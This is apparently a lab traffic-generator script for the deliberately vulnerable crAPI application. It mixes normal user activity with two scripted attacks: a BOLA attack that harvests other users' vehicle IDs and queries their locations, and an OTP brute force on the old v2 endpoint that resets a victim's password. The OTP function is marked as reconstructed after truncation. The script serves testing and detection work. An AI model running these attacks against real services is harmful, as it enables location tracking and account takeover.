"""crAPI 트래픽 생성기 — 정상 사용자 · BOLA 공격자 · 옛 OTP API(v2) 무차별 대입.

모든 요청은 게이트웨이 crapi-web(80)으로 보낸다. 메일 확인은 mailhog API로 한다.
  정상 사용자 3명 : 가입 → 로그인 → 대시보드 · 상품 · 최근 게시글 → (1명) 비밀번호 재설정을 v3 OTP로
  공격자 ①        : 최근 게시글에서 남의 차량 ID 수집 → 차량 위치 조회 (BOLA)
  공격자 ②        : 옛 v2 check-otp로 OTP 15회 대입 (v3에는 횟수 제한이 있음)
"""
import json
import re
import sys
import time
import urllib.error
import urllib.request

WEB = "http://crapi-web:80"
MAIL = "http://mailhog:8025"


def call(method, url, token=None, body=None, ua="Mozilla/5.0 (lab-normal)"):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("User-Agent", ua)
    if data:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            raw = r.read()
            return r.status, json.loads(raw) if raw[:1] in (b"{", b"[") else None
    except urllib.error.HTTPError as e:
        return e.code, None
    except Exception:
        return 0, None


def wait_ready():
    for _ in range(90):
        if call("GET", WEB + "/health")[0] == 200:
            return
        time.sleep(2)
    sys.exit("crapi-web not ready")


def signup_login(n, ua):
    email = f"lab{n}@example.test"
    call("POST", WEB + "/identity/api/auth/signup", body={
        "name": f"lab{n}", "email": email, "number": f"90000000{n:02d}", "password": "Lab!pass123"}, ua=ua)
    s, d = call("POST", WEB + "/identity/api/auth/login", body={"email": email, "password": "Lab!pass123"}, ua=ua)
    return email, (d or {}).get("token")


def latest_otp(email):
    """mailhog에서 가장 최근 OTP 메일의 숫자 4자리"""
    s, d = call("GET", MAIL + "/api/v2/messages?limit=20", ua="lab-mailcheck")
    for m in (d or {}).get("items", []):
        to = json.dumps(m.get("Content", {}).get("Headers", {}).get("To", []))
        if email in to:
            found = re.findall(r"\b(\d{4})\b", m.get("Content", {}).get("Body", ""))
            if found:
                return found[0]
    return None


def normal_user(n):
    ua = f"Mozilla/5.0 (lab-normal; lab{n})"
    email, tok = signup_login(n, ua)
    call("GET", WEB + "/identity/api/v2/user/dashboard", tok, ua=ua)
    call("GET", WEB + "/identity/api/v2/vehicle/vehicles", tok, ua=ua)
    call("GET", WEB + "/workshop/api/shop/products", tok, ua=ua)
    call("GET", WEB + "/community/api/v2/community/posts/recent", tok, ua=ua)
    call("GET", WEB + "/workshop/api/shop/orders/all", tok, ua=ua)
    return email, tok


def normal_reset_v3(email):
    ua = "Mozilla/5.0 (lab-normal; reset)"
    call("POST", WEB + "/identity/api/auth/forget-password", body={"email": email}, ua=ua)
    time.sleep(2)
    otp = latest_otp(email) or "0000"
    call("POST", WEB + "/identity/api/auth/v3/check-otp", body={"email": email, "otp": otp, "password": "Lab!pass456"}, ua=ua)


def attacker_bola(tok):
    ua = "python-requests/2.31"
    s, d = call("GET", WEB + "/community/api/v2/community/posts/recent", tok, ua=ua)
    posts = d.get("posts", d) if isinstance(d, dict) else (d or [])
    vids = []
    for p in posts if isinstance(posts, list) else []:
        v = (p.get("author") or {}).get("vehicleid")
        if v and v not in vids:
            vids.append(v)
    for v in vids:
        call("GET", WEB + f"/identity/api/v2/vehicle/{v}/location", tok, ua=ua)
        time.sleep(0.2)
    return len(vids)


def attacker_otp_v2(victim_email):
    ua = "python-requests/2.31"
    # 2026-12-27 복원: 커밋된 파일이 이 줄 중간에서 잘려 있었다. 아래는 맨 위 설명(옛 v2 check-otp 15회 대입)대로 다시 쓴 것.
    call("POST", WEB + "/identity/api/auth/forget-password", body={"email": victim_email}, ua=ua)
    codes = []
    for i in range(15):
        s, _ = call("POST", WEB + "/identity/api/auth/v2/check-otp",
                    body={"email": victim_email, "otp": f"{i:04d}", "password": "Pwned!123"}, ua=ua)
        codes.append(s)
        time.sleep(0.2)
    return codes


def main():
    wait_ready()
    users = [normal_user(n) for n in range(1, 4)]
    normal_reset_v3(users[0][0])
    _, atk_tok = signup_login(99, "python-requests/2.31")
    n_bola = attacker_bola(atk_tok)
    codes = attacker_otp_v2(users[1][0])
    print(f"정상 사용자 {len(users)}명 · BOLA 차량 위치 조회 {n_bola}건 · v2 OTP 대입 응답 코드 {codes}")


if __name__ == "__main__":
    main()
